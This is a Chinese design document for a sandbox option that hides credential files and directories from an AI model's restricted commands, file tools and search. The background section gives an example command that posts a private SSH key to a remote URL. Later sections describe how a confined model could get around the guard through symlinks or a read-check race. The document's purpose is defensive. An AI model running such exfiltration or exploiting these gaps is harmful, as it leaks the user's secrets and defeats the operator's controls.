# 设计：`denyReads`——对受限会话隐藏密钥路径

Date: 2026-12-03

## Status

已裁决（2026-12-03）并执行到工作项 7，整分支的终审待做（2026-12-04）。维护者确认了三点：
默认关闭；第一版只做全局名单；一个设置同时管命令和模型的读取入口。实施计划见
[2026-12-03-deny-reads](../plans/2026-12-03-deny-reads.md)。执行期间的修正（R1–R17）记在该计划的
「执行中的修正」一节；其中改变行为的 R5、R6、R9、R10、R12、R13 已经并入本文对应章节。本文是设计，不是现行
行为或发布承诺；实现状态以计划顶部的「执行状态」表为准。

## 背景与目的

沙箱现在只约束“写”。受限命令以发行版用户身份运行，能读到整个家目录，所以在 `read-only` 模式下，
`curl -d @~/.ssh/id_ed2550 https://…` 这样的一条命令不受任何限制。

2026 年的主流实现已经把“读”纳入策略面。Claude Code 的沙箱（bubblewrap）提供 `denyRead` /
`allowRead`：默认不隐藏任何路径，由用户自行配置；被挡的目录挂空的 tmpfs，被挡的文件盖 `/dev/null`。
它的 `denyRead` 只管命令，不管读文件工具，要另外配一条权限规则。

本设计给插件一个对应的能力，并把两个入口并到一个设置里：操作者列出若干路径，受限会话中模型能
用到的读取入口都看不到它们。

## 目标

1. 名单中的目录对受限命令呈现为空的只读目录；名单中的文件读不出内容。
2. 模型的读文件、列目录、搜索工具对名单内的路径给出明确的拒绝说明；改动文件的工具对名单内的
   目标同样拒绝，不留“先读后写”的口子。
3. 未配置时行为与现在一致：不加挂载，不多一次往返。
4. 失败关闭：名单解析不了，就不启动受限命令。

## 非目标

- 不默认开启，不改变 `read-only` / `workspace-write` 两个模式的现有含义。
- 不做按项目区分的名单。
- 不处理环境变量里的令牌。
- 不对根平面生效：GUI 文件树、目录选择器、人开的终端、`fs-routing` 行、根 `sandbox-wsl` 行都不
  隐藏。那些界面是给人或宿主平面用的。
- 不做 `allowRead`（在挡住的大范围里再放行小块）、通配符、按命令豁免。
- 第一版不给 doctor 加检查行，不给模型加环境事实（见“未决与后续”）。

## 反目标

下面任何一条成立，都算做失败：

- 只挡命令，不挡读文件工具或搜索工具。模型可以先用工具把私钥读出来，再把内容写进命令。
- 拒绝信息让模型以为“申请更高权限”是正解，诱导用户一路点到完全放开。
- 配置了却不生效，而且没有任何提示。例如路径不存在被静默跳过，日志里也查不到。

## 约束

- `src/bwrap.ts` 是所有约束点共用的参数构建器，保持无依赖的纯函数；`lib/` 由构建生成。
- 模型可用的读取入口分属三行：
  - `wsl-shell`：命令；
  - `wsl-fs`：读文件、列目录；
  - `subprocess-wsl`：搜索。`dsh-tool-fs-search` 经根 subprocess 行在发行版里跑 `rg`，不受约束。
- bubblewrap 0.11.1 在本机的实测（2026-12-03）：
  - `--tmpfs P --remount-ro P` 让目录为空且不可写；
  - `--ro-bind /dev/null F` 让文件读出 `Permission denied`；
  - 遮蔽排在可写绑定之后时，遮蔽优先；
  - 目标不存在时 bwrap 报错（`Can't mkdir …`），调用方必须先过滤；
  - `--tmpfs` 不能盖在普通文件上；
  - 没有 `--ro-tmpfs`；带文件描述符的参数（`--ro-bind-data`）在一次性 `wsl.exe` 路径上不可用，因为
    `wsl.exe` 不转发额外的描述符。
- 上游 `tool-fs` 只对 `FS_SANDBOX_DENIED` 生成“放宽权限”的提示；其他错误码原样到达模型
  （`packages/fs/tool-fs/src/sandbox.ts`，alpha.3）。
- 只在受限模式生效。`sandbox: false` 或 `danger-full-access` 时不解析、不遮蔽、不拒绝，与
  `socketMasksFor` 走同一道门。
- ripgrep 15.1.0 在本机的实测（2026-12-03），搜索面的排除参数据此而定：
  - 多个 `--glob` 之间，后匹配的规则胜出。排除规则排在工具自带的包含规则之后才生效，排在前面会被
    压过。所以排除参数必须紧贴 `--` 之前插入。
  - glob 按相对工作目录的路径匹配；开头的 `/` 把规则锚定在目录树顶层。`!/creds` 只排除顶层的
    `creds`，`!creds` 会连子目录里的同名文件一起排除。
  - 命令行上显式给出的符号链接会被跟随，遍历中遇到的符号链接不会被跟随。所以显式目标要按物理
    路径判断。
- 嵌套的遮蔽会让 bwrap 报错（`--tmpfs` 盖住父目录后，子路径已不可创建）。解析器只保留最外层
  的条目。
- 受限命令仍可在工作区里创建指向名单路径的符号链接。不受约束的读取 agent 会跟随它，所以读文件
  工具的检查必须比对物理路径，不能只比对模型给出的写法。
- `wsl.exe --exec sh -c` 下 `$HOME` 已设置，探测脚本可以自己展开 `~`。

## 方案比较

| 方案 | 做法 | 代价 | 结论 |
|---|---|---|---|
| A. bubblewrap 挂载遮蔽 | 目录盖空的只读 tmpfs，文件盖 `/dev/null`，与现有 `/mnt` 遮蔽、socket 遮蔽同一条路 | 发行版内没有新依赖；驻留路径和一次性路径用同一份 argv；读文件工具和搜索要另外加一道宿主侧检查 | 选定 |
| B. Landlock 内核拒绝读 | 沙箱里多一个启动器，对名单路径返回 `EACCES` | 要给原生 agent 加子命令；拒绝的报错方言变了；更适合和第 2 项（网络）一起做 | 不做 |
| C. 用独立的低权限用户跑命令 | Claude Code 沙箱在 Windows 上的做法 | 等于重做会话运行时；“用你自己的环境”这个卖点也没了 | 不做 |

## 设计

### 配置

- 键名 `denyReads`，字符串数组，默认空。加在 `wsl-shell`、`wsl-fs`、`subprocess-wsl` 三行，三行写
  同一份名单。这与 `writableRoots` 的现有约定相同；名单不一致时命令与写入会各自拿到一个运行时。
- 条目可以是 `~`、`~/…`（当前发行版的家目录）或绝对 Linux 路径。UNC、盘符路径、相对路径在首次
  使用时报配置错误，做法同 `SandboxInvalidRootError`。
- 文档给出一份推荐名单，只含纯凭据路径：`~/.ssh`、`~/.aws`、`~/.config/gh`、
  `~/.git-credentials`、`~/.netrc`、`~/.kube`、`~/.azure`、`~/.config/gcloud`、
  `~/.docker/config.json`。
- 推荐名单不含 `~/.npmrc`。它同时存着镜像源配置，挡了会影响依赖安装。

### 解析

新模块 `src/deny-reads.ts`，仿照 `socket-isolation.ts` 和 `writable-roots.ts`。

- 输入配置的名单，输出 `{ dirs, files, skipped }`。
- 每个条目在发行版内解析成物理路径（跟随符号链接）并判断类型。目录进 `dirs`，普通文件进
  `files`，不存在或其他类型的条目进 `skipped` 并带原因。
- 一次 `wsl.exe --exec sh -c` 往返。按 `(wslPath, distro, 名单)` 缓存，有效期与 socket 事实相同
  （60 秒）。
- 探测失败时，受限操作以 `SandboxUnavailableError` 拒绝，不启动无遮蔽的常驻；探测输出残缺
  或不是脚本的输出同样算失败，不把少报的结果当成功缓存（执行中的修正 R5）。
- `~` 由探测脚本用发行版里的 `$HOME` 展开，宿主侧不需要另查家目录。`$HOME` 为空时，每一个
  `~` 或 `~/…` 条目都进 `skipped`，不把 `~/…` 展开成字面路径去探测（执行中的修正 R6）。
- 配置冲突报配置错误：
  - `writableRoots` 的条目等于或位于名单路径之内；
  - 工作区根本身等于或位于名单路径之内。这时会话会看不到自己的工作区，所以拒绝并说明。
- 名单路径位于工作区或可写根之内是允许的，遮蔽优先。

### 命令面

涉及 `src/wsl-shell.ts`、`session-runtime.ts`、`agent-confined.ts`、`sandbox-core.ts`、`bwrap.ts`。

- `bwrapProfileArgs` 新增选项 `denyMasks`，在其他遮蔽的同一位置追加参数。每个目录是
  `--tmpfs D --remount-ro D`，每个文件是 `--ro-bind /dev/null F`。
- `WslSandbox.confine` 的 `options` 增加 `denyMasks`，与 `socketMasks` 同路传入。
- 会话运行时的 key 和受限写入常驻的 key 都加入遮蔽后的名单，因为挂载表在常驻的生命周期内固定。
- 命令面没有提示文字。模型看到的是空目录或 `Permission denied`。解释靠文档和读工具的拒绝信息。

### 文件工具面

涉及 `src/wsl-filesystem.ts` 和 `fs-decisions.ts`。

- 新增拒绝 `readDeniedRefusal`。错误码 `FS_READ_DENIED` 是插件自造码，做法同
  `FS_OUTSIDE_DISTRO`。文案是固定的英文：
  `cannot read "<path>": the path is hidden from this session by denyReads (an operator setting). It is not a workspace fence, so a wider permission mode is not the remedy; ask the user to run the step themselves or to change denyReads.`
- 生效的方法：`stat`、`lstat`、`readText`、`streamText`、`readBytes`、`readByteRange`、`listDir`、
  `watch`。
- 名单为空时整段跳过，零开销。名单非空时先用 `resolve` 取目标的物理路径再比对，防止经符号链接
  绕过。代价是每次读多一次 stat 级往返（GUI 预览后端实测 `stat` p95 2.7 ms）。
- **变更入口同样拒绝**（执行中的修正 R9）：`writeText`、`writeBytes`、`editText`、`patchText`、
  `deleteFile` 的目标，`moveFile` 的源与目的地，在任何读取或写入发生之前按物理路径检查名单。
  起因：文件工具的变更实现会先用不受约束的常驻读目标——带补丁集的移动会把名单内文件的内容
  写到名单外并返回给模型，编辑类操作的两种报错则构成内容试探口子。用的是每次调用的策略模式：
  `workspace-write` 设守卫，`danger-full-access` 不设，`read-only` 保持原有的模式拒绝在前。
  错误码沿用 `FS_READ_DENIED`，文案以 `cannot modify "<path>":` 开头，其余相同。
- 读取遇名单探测失败时得到 `FS_IO_ERROR`（消息带原因），与变更入口一致，不抛出裸的沙箱错误。
- **已知边界**（执行中的修正 R10）：判定与实际读取是两步，中间有一个固有窗口——模型若用后台
  命令在工作区里把一个目录在真实目录与指向名单目录的符号链接之间高速切换，读文件工具有概率
  读到名单内的文件。本设计不封堵它；彻底的封法见「未决与后续」。
- `wsl-fs` 的受限写入常驻带上同一份遮蔽，这样它和命令面共用同一个会话运行时。

### 搜索面

涉及 `src/search-route.ts`、`search-exec.ts`、`subprocess.ts`。

- `dsh-tool-fs-search` 的参数形状是固定的：grep 和 glob 都把搜索目标放在 `--` 之后，没给目标时搜索
  工作区。
- `searchExecutionHandle` 增加一个异步的 `guard`，在 `done` 开头解析名单，然后三选一：
  - 搜索目标按物理路径等于或位于名单路径之内：以 rg 的错误码 2 结束，stderr 写明路径被
    `denyReads` 隐藏。文案走 `messages.ts` 的本地化目录，与其他搜索失败一致。
  - 名单路径位于搜索目标之内：追加排除参数，写成相对工作目录的锚定形式（目录
    `!/<相对路径>/**`，文件 `!/<相对路径>`；路径里的 `\`、`*`、`?`、`[`、`]`、`{`、`}` 转义），
    插在工具自带的 `--glob=` 之后、`--` 之前。
  - **搜索目标的写法不规范**（执行中的修正 R12）：以 rg 的错误码 2 结束，stderr 说明写法不被
    接受、应改用工作目录内的普通相对路径。名单非空时，目标必须规范地落在工作目录之内：相对
    写法不含 `..`、空段和中间的 `.` 段（允许开头的 `./` 和结尾的 `/`）；绝对写法等于工作目录或
    在其内。原因：实测（rg 15.1.0）排除参数按相对工作目录的路径匹配，而 rg 给文件起名用的是
    目标的原始写法，所以 `..`、`src/../src`、工作目录之外的绝对路径这类写法下排除不生效，名单
    内的文件会照常被搜出。代价：名单开启后搜索工具只能搜工作目录之内，且不看权限模式（根
    `subprocess-wsl` 行拿不到会话模式）；要搜别处用命令，命令的 profile 里有遮蔽。
  - **工作目录经由符号链接到达**（执行中的修正 R13）：绝对写法一律拒绝。rg 的排除参数以它自己的
    物理工作目录为基准做相对匹配，而它给绝对目标的文件起名用的是目标的写法；工作目录是符号链接
    时两者对不上，排除不生效。守卫只在存在绝对目标时多解析一次工作目录的物理路径；相对写法不受
    影响。
  - 都不涉及：原样执行。
- 每个显式目标先经读取 agent 的 `realpath` 取物理路径再判断，一次搜索每个目标多一次往返。
  取不到物理路径（agent 不在、目标无法解析）、或名单本身解析失败时，拒绝这次搜索，不退回到
  不带排除参数的执行。一次性回退路径使用同一份带排除参数的 argv。
- 名单为空时 `guard` 不挂载，搜索路径一个字节都不变。

### 文档与门禁

- 双语成对，先中文后英文：CONFIGURATION（新键与配方）、ARCHITECTURE（沙箱节与错误码表）、
  LIMITATIONS、SECURITY。两份 README 的 Sandbox 节各加一句。
- `REQUIREMENTS.zh.md` 登记 R33。
- `cordis.patch.yml` 的三行加注释示例。`scripts/profile-preset.mjs` 如果校验已知键，同步更新。
- 没有默认值变化，MIGRATION 不需要条目。

### 验证

- 单测直接跑 `lib/`：
  - 新增 `test/deny-reads.test.mjs`：解析器的目录、文件、缺失、符号链接、冲突、探测失败各一条，
    注入假的 `run`；
  - `test/sandbox.test.mjs` 断言遮蔽的位置在可写绑定之后；
  - `test/fs-decisions.test.mjs` 增加拒绝；
  - 搜索 guard 的 handle 测试；三行的 schema 测试。
  - 覆盖率门槛不变。
- 真机探针：`test/probe/sandbox.sh` 加 6 条腿——目录为空、目录不可写、文件不可读、遮蔽压过
  包含它的可写授权、随包解析器在真实发行版上对目录/文件/缺失条目的判定、随包搜索守卫的排除
  参数在真实 rg 上的效果。读文件工具的拒绝是宿主侧逻辑，由单测覆盖（`provider.test.mjs`）。
  闭合套件仍是 19 项。
- 提交前跑 `pnpm test`；真机变更按贡献指南跑闭合探针。

## 我的裁定

以下几条是我的提议，维护者没有逐条确认过，请一并核对：

1. 默认名单为空，文档给推荐配方。
2. 键名用 `denyReads`，与 Claude Code 的 `denyRead` 对得上；三行各写一份名单。
3. 读文件工具用专门的拒绝码，不触发上游的“放宽权限”提示。
4. 路径不存在时跳过，不造占位。Claude Code 会造占位并在结束后删除，这里不做。
5. doctor 行和模型环境事实放到后续。

## 未决与后续

- 命令面的自解释。两种做法都未做：被遮蔽的目录里放一个说明文件（要往发行版缓存多暂存一个文件，
  或给 agent 协议加描述符传递）；或给模型加 `DSH_WSL_DENY_READ` 事实（`wsl-shell-env` 是独立的一
  行，名单要再抄一份）。
- doctor 的 `sandbox.deny-reads` 行：显示每个发行版实际生效和被跳过的条目。第一版里被跳过的条目
  只进应用日志。
- 第 3 项“严格模式”把 `denyReads` 纳入 `preset --strict`。
- `allowRead` 式的小块放行、按项目的名单。
- 根 `sandbox-wsl` 行不带 `denyReads`。经 `ctx.sandbox` 约束的宿主平面调用方（forge 面板的 git、
  worktree 服务）不执行模型写的代码；`ptc-runtime` 的 worker 目前在发行版会话里被拒绝。将来如果
  放开 ptc-runtime，必须先给它补上遮蔽。
- **读守卫的竞态窗口（需要维护者决定）。** 判定与实际读取是两步，宿主侧的路径检查关不上这个
  窗口。彻底的封法是：名单非空时让读文件走带遮蔽的受限常驻（与受限写入常驻同一机制），由内核
  执行遮蔽，符号链接怎么翻转都读不到。这是设计级改动，约几十行加测试，只在名单开启时改变读取
  路径；`sessionSandbox: false` 的部署没有会话运行时，需要单独决定。建议作为本功能之后的下一个
  设计项。
- 探测失败与配置错误的报错文字：目前套用上游 `SandboxUnavailableError` 的模板（先讲
  bubblewrap、Landlock、ACL，再建议放宽到 `danger-full-access`），名单相关的原因排在末尾，对
  操作者名单不是贴切的指引。命令面自 Task 3 起就是这样。建议开跟进项，几个面一起改。

## 留给实现者

- 解析脚本的写法：一条 `sh -c` 循环，还是拆成 find / stat。
- `skipped` 条目的日志级别和格式。
- 缓存实现：复用 `socket-isolation.ts` 的 TTL 缓存，还是 `probe-cache.ts`。
- （已裁定，见 R12）搜索排除参数的写法：相对工作目录的锚定形式，只对规范地落在工作目录之内的
  目标写法生效，其余写法拒绝。
